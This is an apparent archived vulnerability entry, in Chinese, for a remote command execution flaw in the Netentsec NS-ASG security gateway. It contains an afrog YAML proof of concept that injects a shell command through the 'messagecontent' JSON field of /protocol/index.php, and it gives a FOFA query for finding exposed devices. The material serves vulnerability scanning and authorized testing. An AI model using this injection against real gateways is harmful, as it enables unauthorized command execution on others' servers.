---
title: 'netentsec-ns-asg-rce: 网康 NS-ASG安全网关 index.php 远程命令执行漏洞'
cve: ''
severity: 高危
type: ''
vendor: 网康
product: 网康NS ASG安全网关
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/netentsec-ns-asg-rce.yaml
biupoc_url: https://poc.biu.life/ti/jgjcQfKNx5AisB1BxJtL21QTpToHoiXyDSI28sDveVKNfIlB0fgoWMt4wCOivVfP6gWLPNrrhxRyiFmjmrQDXIB3_IlOUSsZD7KZbmUOTX3jGQoJ6yzjjSmY67r9IddRSb5wf5hbv292W2g
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E7%BD%91%E5%BA%B7-NS-ASG%E5%AE%89%E5%85%A8%E7%BD%91%E5%85%B3-index.php-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://github.com/cqr-cryeye-forks/goby-pocs/blob/main/Netentsec-NS-ASG-index.php-RCE.json
- https://www.ddpoc.com/poc/DVB-2023-4072.html
- https://trustcomputing.com.cn/bbs/viewthread.php?tid=475
- https://blog.csdn.net/qq_39342001/article/details/136779572
- https://peiqi.wgpsec.org/wiki/iot/%E5%A5%87%E5%AE%89%E4%BF%A1/%E7%BD%91%E5%BA%B7%20%E4%B8%8B%E4%B8%80%E4%BB%A3%E9%98%B2%E7%81%AB%E5%A2%99%20HeartBeat.php%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.html
- https://avd.aliyun.com/detail?id=AVD-2024-2330
---

# netentsec-ns-asg-rce: 网康 NS-ASG安全网关 index.php 远程命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/jgjcQfKNx5AisB1BxJtL21QTpToHoiXyDSI28sDveVKNfIlB0fgoWMt4wCOivVfP6gWLPNrrhxRyiFmjmrQDXIB3_IlOUSsZD7KZbmUOTX3jGQoJ6yzjjSmY67r9IddRSb5wf5hbv292W2g) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：网康NS ASG安全网关
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

网康 NS-ASG安全网关 index.php文件存在远程命令执行漏洞，攻击者通过构造特殊的请求包可以获取服务器权限fofa: title=="网康 NS-ASG 应用安全网关"

## PoC

```yaml
id: netentsec-ns-asg-rce

info:
  name: 网康 NS-ASG安全网关 index.php 远程命令执行漏洞
  author: zan8in
  severity: high
  verified: true
  description: |-
    网康 NS-ASG安全网关 index.php文件存在远程命令执行漏洞，攻击者通过构造特殊的请求包可以获取服务器权限
    fofa: title=="网康 NS-ASG 应用安全网关"
  tags: netentsec,rce,网康
  created: 2025/03/19

set:
  randstr: randomLowercase(6)
rules:
  r0:
    request:
      method: POST
      path: /protocol/index.php
      body: jsoncontent={"protocolType":"getsysdatetime","messagecontent":"1;id>{{randstr}}.txt;"}
    expression: response.status == 200
  r1:
    request:
      method: GET
      path: /protocol/{{randstr}}.txt
    expression: response.status == 200 && "((u|g)id|groups)=[0-9]{1,4}\\([a-z0-9]+\\)".bmatches(response.body)
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_netentsec-ns-asg-rce-网康-ns-asg安全网关-index-php-远程命令执行漏洞.yaml`](../../pocs/2025/2025_netentsec-ns-asg-rce-网康-ns-asg安全网关-index-php-远程命令执行漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/netentsec-ns-asg-rce.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E7%BD%91%E5%BA%B7-NS-ASG%E5%AE%89%E5%85%A8%E7%BD%91%E5%85%B3-index.php-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://github.com/cqr-cryeye-forks/goby-pocs/blob/main/Netentsec-NS-ASG-index.php-RCE.json
- https://www.ddpoc.com/poc/DVB-2023-4072.html
- https://trustcomputing.com.cn/bbs/viewthread.php?tid=475
- https://blog.csdn.net/qq_39342001/article/details/136779572
- https://peiqi.wgpsec.org/wiki/iot/%E5%A5%87%E5%AE%89%E4%BF%A1/%E7%BD%91%E5%BA%B7%20%E4%B8%8B%E4%B8%80%E4%BB%A3%E9%98%B2%E7%81%AB%E5%A2%99%20HeartBeat.php%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.html
- https://avd.aliyun.com/detail?id=AVD-2024-2330
